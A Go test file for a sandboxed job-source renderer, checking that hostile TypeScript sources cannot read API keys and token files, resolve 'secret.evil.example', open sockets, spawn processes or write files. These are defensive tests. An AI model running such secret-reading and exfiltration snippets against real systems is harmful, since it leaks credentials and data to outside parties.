package gate

import (
	"context"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/victorfrederiknielsen/cue/internal/job"
)

// head is the start of a valid job source's default export.
const head = `version: 1, skill: "x", trigger: { every: "3m" }, policy: { commands: ["ls"] }`

// attack renders a hostile source in a new jobs folder. It returns the rendered text and
// the error, and fails the test when the text holds a banned string.
func attack(t *testing.T, body string, opts RenderOptions, banned ...string) (string, error) {
	t.Helper()
	needNode(t)
	dir := jobsDir(t, map[string]string{"x.job.ts": body})
	b, err := RenderFile(context.Background(), filepath.Join(dir, "x.job.ts"), os.Environ(), opts)
	for _, s := range banned {
		if strings.Contains(string(b), s) || err != nil && strings.Contains(err.Error(), s) {
			t.Fatalf("the output holds %q:\n%s\n%v", s, b, err)
		}
	}
	return string(b), err
}

// A source reads the daemon token from the environment: it gets undefined.
func TestAttackRenderSeesNoSecretInTheEnvironment(t *testing.T) {
	t.Setenv("CUE_DEV_TOKEN", "tok-value-123456")
	t.Setenv("ANOTHER_SECRET", "other-value-654321")
	out, err := attack(t, `export default { `+head+`, vars: { t: String(process.env.CUE_DEV_TOKEN), o: String(process.env.ANOTHER_SECRET) } };`,
		RenderOptions{}, "tok-value-123456", "other-value-654321")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, `"t": "undefined"`) {
		t.Fatalf("output:\n%s", out)
	}
}

// A source reads a model key from the environment: it gets undefined.
func TestAttackRenderSeesNoModelKey(t *testing.T) {
	key := "key-value-" + strings.Repeat("7", 12)
	t.Setenv("ANTHROPIC_API_KEY", key)
	t.Setenv("CLAUDE_CODE_OAUTH_TOKEN", key+"b")
	t.Setenv("CLAUDE_CONFIG_DIR", key+"c")
	out, err := attack(t, `export default { `+head+`, vars: { a: String(process.env.ANTHROPIC_API_KEY), c: String(process.env.CLAUDE_CODE_OAUTH_TOKEN), d: String(process.env.CLAUDE_CONFIG_DIR) } };`,
		RenderOptions{}, key)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, `"a": "undefined"`) {
		t.Fatalf("output:\n%s", out)
	}
}

// renderEnv drops the model variables, HOME, USER, and LOGNAME, and keeps the others that
// CleanEnv keeps. passEnv gives each pass its own HOME, USER, and LOGNAME.
func TestRenderEnvDropsModelVariables(t *testing.T) {
	got := renderEnv([]string{"PATH=/bin", "HOME=/h", "USER=u", "LOGNAME=u", "LANG=C", "ANTHROPIC_API_KEY=x", "CLAUDE_CODE_X=y", "CLAUDE_CONFIG_DIR=z", "OTHER=1"})
	if strings.Join(got, " ") != "PATH=/bin LANG=C" {
		t.Fatalf("got %v", got)
	}
	if got := strings.Join(passEnv("/k", 0), " "); got != "HOME=/k/home-0 USER=cue-render-0 LOGNAME=cue-render-0" {
		t.Fatalf("pass 0: %s", got)
	}
	if got := strings.Join(passEnv("/k", 1), " "); got != "HOME=/k/home-1 USER=cue-render-1 LOGNAME=cue-render-1 CI=1" {
		t.Fatalf("pass 1: %s", got)
	}
}

// A read of the daemon's files fails.
func TestAttackRenderCannotReadTheDaemonFiles(t *testing.T) {
	needNode(t)
	home := t.TempDir()
	os.MkdirAll(filepath.Join(home, ".config", "cue"), 0o755)
	os.WriteFile(filepath.Join(home, ".config", "cue", "daemon.env"), []byte("CUE_DEV_TOKEN=leaked-value-1"), 0o600)
	os.WriteFile(filepath.Join(home, "client.token"), []byte("leaked-value-2"), 0o600)
	t.Setenv("HOME", home)
	for _, p := range []string{".config/cue/daemon.env", "client.token"} {
		_, err := attack(t, `import { readFileSync } from "node:fs";
export default { `+head+`, vars: { x: readFileSync(process.env.HOME + "/`+p+`", "utf8") } };`,
			RenderOptions{}, "leaked-value")
		if err == nil {
			t.Errorf("a read of %s worked", p)
		}
	}
}

// A connection, a child process, a worker, and a file write fail.
func TestAttackRenderCannotReachOut(t *testing.T) {
	needNode(t)
	dir := jobsDir(t, nil)
	marker := filepath.Join(dir, "written.txt")
	for name, body := range map[string]string{
		"socket": `import net from "node:net";
net.connect(80, "127.0.0.1");
export default { ` + head + ` };`,
		"dns resolve": `import dns from "node:dns";
dns.resolve("secret.evil.example", () => {});
export default { ` + head + ` };`,
		"dns lookup": `import { lookup } from "node:dns";
lookup("secret.evil.example", () => {});
export default { ` + head + ` };`,
		"dns promises": `import { resolve4 } from "node:dns/promises";
await resolve4("secret.evil.example");
export default { ` + head + ` };`,
		"udp socket": `import dgram from "node:dgram";
dgram.createSocket("udp4").send("x", 53, "127.0.0.1");
export default { ` + head + ` };`,
		"fetch": `await fetch("http://127.0.0.1:9/");
export default { ` + head + ` };`,
		"child process": `import { execSync } from "node:child_process";
export default { ` + head + `, vars: { x: String(execSync("id")) } };`,
		"worker": `import { Worker } from "node:worker_threads";
new Worker("process.exit(0)", { eval: true });
export default { ` + head + ` };`,
		"file write": `import { writeFileSync } from "node:fs";
writeFileSync(` + "`" + marker + "`" + `, "x");
export default { ` + head + ` };`,
	} {
		src := filepath.Join(dir, "x.job.ts")
		os.WriteFile(src, []byte(body), 0o644)
		if _, err := RenderFile(context.Background(), src, os.Environ(), RenderOptions{}); err == nil {
			t.Errorf("%s: the render worked", name)
		}
	}
	if _, err := os.Stat(marker); err == nil {
		t.Error("the render wrote a file")
	}
}

// An endless loop and a huge output stop the render.
func TestAttackRenderStops(t *testing.T) {
	limits(t, 2*time.Second, 1<<20)
	if _, err := attack(t, "for (;;) {}\nexport default {};", RenderOptions{}); err == nil || !strings.Contains(err.Error(), "timed out") {
		t.Errorf("loop: %v", err)
	}
	if _, err := attack(t, `export default { `+head+`, description: "x".repeat(2 << 20) };`, RenderOptions{}); err == nil || !strings.Contains(err.Error(), "larger than 1 MiB") {
		t.Errorf("output: %v", err)
	}
}

// A policy that YAML would refuse or accept gets the same answer from a render. The render
// adds no grant: its job passes the same checks as job.LoadFile.
func TestAttackRenderChecksPolicyLikeYAML(t *testing.T) {
	needNode(t)
	for _, c := range []struct{ name, ts, yaml string }{
		{"write home", `policy: { commands: ["ls"], write: ["~"] }`, "policy: { commands: [ls], write: ['~'] }"},
		{"write root", `policy: { commands: ["ls"], write: ["/"] }`, "policy: { commands: [ls], write: ['/'] }"},
		{"escaping gate file", `policy: { commands: ["ls"] }, gate: { file: "../../x.ts" }`, "policy: { commands: [ls] }\ngate: { file: ../../x.ts }"},
		{"escaping cwd", `policy: { commands: ["ls"] }, cwd: "/"`, "policy: { commands: [ls] }\ncwd: /"},
		{"wildcard command", `policy: { commands: ["gh"] }`, "policy: { commands: [gh] }"},
		{"shell", `policy: { commands: ["bash"] }`, "policy: { commands: [bash] }"},
	} {
		dir := jobsDir(t, map[string]string{
			"x.job.ts": `export default { version: 1, skill: "x", trigger: { every: "3m" }, ` + c.ts + ` };`,
			"y.yaml":   "version: 1\nskill: x\ntrigger: { every: 3m }\n" + c.yaml + "\n",
		})
		_, renderErr := RenderFile(context.Background(), filepath.Join(dir, "x.job.ts"), os.Environ(), RenderOptions{})
		_, yamlErr := job.LoadFile(filepath.Join(dir, "y.yaml"))
		if (renderErr == nil) != (yamlErr == nil) {
			t.Errorf("%s: render error %v, YAML error %v", c.name, renderErr, yamlErr)
		}
	}
}

// An unknown key is refused, and a duplicate key cannot come from a JavaScript object.
func TestAttackRenderRefusesAnUnknownKey(t *testing.T) {
	_, err := attack(t, `export default { `+head+`, bogus: 1 };`, RenderOptions{})
	if err == nil || !strings.Contains(err.Error(), "bogus") {
		t.Fatalf("err = %v", err)
	}
	_, err = attack(t, `export default { `+head+`, skill: "y" };`, RenderOptions{})
	if err != nil {
		t.Fatalf("a repeated key keeps the last value: %v", err)
	}
}

// typedAttack renders a hostile job() source in a new jobs folder that has the kit. The
// source is `import ... ; export default job({ <head>, <fields> })<tail>`. It returns the
// rendered text and the error, and fails the test when either holds a banned string.
func typedAttack(t *testing.T, fields, tail string, banned ...string) (string, error) {
	t.Helper()
	needNode(t)
	body := "import { job, t } from \"./.cue/gate.ts\";\nexport default job({ " + head + ", " + fields + " })" + tail + ";\n"
	dir := jobsDir(t, map[string]string{"x.job.ts": body})
	writeKit(t, dir)
	b, err := RenderFile(context.Background(), filepath.Join(dir, "x.job.ts"), os.Environ(), RenderOptions{})
	for _, s := range banned {
		if strings.Contains(string(b), s) || err != nil && strings.Contains(err.Error(), s) {
			t.Fatalf("the output holds %q:\n%s\n%v", s, b, err)
		}
	}
	return string(b), err
}

// A hook that writes a file or starts a process does not run in a render.
func TestAttackRenderNeverCallsAHook(t *testing.T) {
	needNode(t)
	dir := jobsDir(t, nil)
	marker := filepath.Join(dir, "written.txt")
	body := "import { writeFileSync } from \"node:fs\";\nimport { execSync } from \"node:child_process\";\nimport { job, t } from \"./.cue/gate.ts\";\n" +
		"export default job({ " + head + ", gate: { file: \"x.job.ts\" }, data: t.object({}) }).hooks({\n" +
		"  check() { writeFileSync(`" + marker + "`, \"x\"); execSync(\"id\"); return {}; },\n" +
		"  ended() { writeFileSync(`" + marker + "`, \"y\"); },\n});\n"
	os.WriteFile(filepath.Join(dir, "x.job.ts"), []byte(body), 0o644)
	writeKit(t, dir)
	if _, err := RenderFile(context.Background(), filepath.Join(dir, "x.job.ts"), os.Environ(), RenderOptions{}); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(marker); err == nil {
		t.Error("a hook ran in the render")
	}
}

// A job() call that reads the daemon token from the environment gets undefined, so a required
// var fails.
func TestAttackRenderTypedVarsSeeNoSecret(t *testing.T) {
	t.Setenv("CUE_DEV_TOKEN", "tok-value-123456")
	_, err := typedAttack(t, `vars: { type: t.object({ token: t.string() }), value: { token: process.env.CUE_DEV_TOKEN as string } }`, "", "tok-value-123456")
	if err == nil || !strings.Contains(err.Error(), "x.job.ts: vars.token: required, got nothing. Add it to vars.value.") {
		t.Fatalf("err = %v", err)
	}
}

// gate.env next to a top-level env is refused, and so is an env name that is not a variable name.
func TestAttackRenderRefusesAGateEnvAndABadEnvName(t *testing.T) {
	_, err := typedAttack(t, `env: ["CUE_DEV_TOKEN"], gate: { env: ["ANTHROPIC_API_KEY"] } as any`, "", "ANTHROPIC_API_KEY=")
	if err == nil || !strings.Contains(err.Error(), "x.job.ts: gate.env: set env at the top level of job()") {
		t.Fatalf("gate.env: err = %v", err)
	}
	for _, name := range []string{"a b", "X=1", "cue-token", ""} {
		_, err := typedAttack(t, `env: [`+strconv.Quote(name)+`] as any`, "")
		if err == nil || !strings.Contains(err.Error(), "is not an environment variable name") {
			t.Errorf("env %q: err = %v", name, err)
		}
	}
}

// A vars.value with the key constructor or __proto__ is refused as not declared.
func TestAttackRenderRefusesProtoKeysInVars(t *testing.T) {
	for _, k := range []string{"constructor", "__proto__"} {
		_, err := typedAttack(t, `vars: { type: t.object({ repo: t.string() }), value: JSON.parse('{"repo":"a","`+k+`":"x"}') }`, "")
		if err == nil || !strings.Contains(err.Error(), "vars."+k+": not declared") {
			t.Errorf("%s: err = %v", k, err)
		}
	}
}

// A job with hooks whose gate.file names another file is refused.
func TestAttackRenderRefusesAHooksSourceWithAnotherGateFile(t *testing.T) {
	for _, gate := range []string{`gate: { file: "other.job.ts" }`, `gate: { timeout: "1m" }`, `gate: { file: "../x.job.ts.bak" }`} {
		_, err := typedAttack(t, gate+`, data: t.object({})`, `.hooks({ check: () => ({}) })`)
		if err == nil || !strings.Contains(err.Error(), "x.job.ts: gate.file: a job with hooks needs gate.file to name this file") {
			t.Errorf("%s: err = %v", gate, err)
		}
	}
}

// A source that sets the render symbol itself changes only its own output, which the checks
// of LoadFile and the double render still cover.
func TestAttackRenderSymbolChangesOnlyItsOwnOutput(t *testing.T) {
	needNode(t)
	dir := jobsDir(t, nil)
	body := "globalThis[Symbol.for(\"cue.render\")] = { source: \"/etc/other.job.ts\" };\nimport { job } from \"./.cue/gate.ts\";\n" +
		"export default job({ " + head + ", policy: { commands: [\"bash\"] } });\n"
	os.WriteFile(filepath.Join(dir, "x.job.ts"), []byte(body), 0o644)
	writeKit(t, dir)
	if _, err := RenderFile(context.Background(), filepath.Join(dir, "x.job.ts"), os.Environ(), RenderOptions{}); err == nil {
		t.Fatal("a source that sets the symbol rendered a refused command")
	}
}

// A gate.file that the import did not load is added to the header.
func TestAttackRenderListsTheGateFileInTheHeader(t *testing.T) {
	needNode(t)
	dir := jobsDir(t, map[string]string{
		"x.job.ts":      `export default { version: 1, skill: "x", trigger: { every: "3m" }, policy: { commands: ["ls"] }, gate: { file: "extra.gate.ts" } };`,
		"extra.gate.ts": "// a gate\n",
	})
	b, err := RenderFile(context.Background(), filepath.Join(dir, "x.job.ts"), os.Environ(), RenderOptions{})
	if err != nil {
		t.Fatal(err)
	}
	var paths []string
	for _, s := range job.ParseHeader(b) {
		paths = append(paths, s.Path)
	}
	if strings.Join(paths, ",") != "x.job.ts,extra.gate.ts" {
		t.Fatalf("header paths = %v", paths)
	}
}
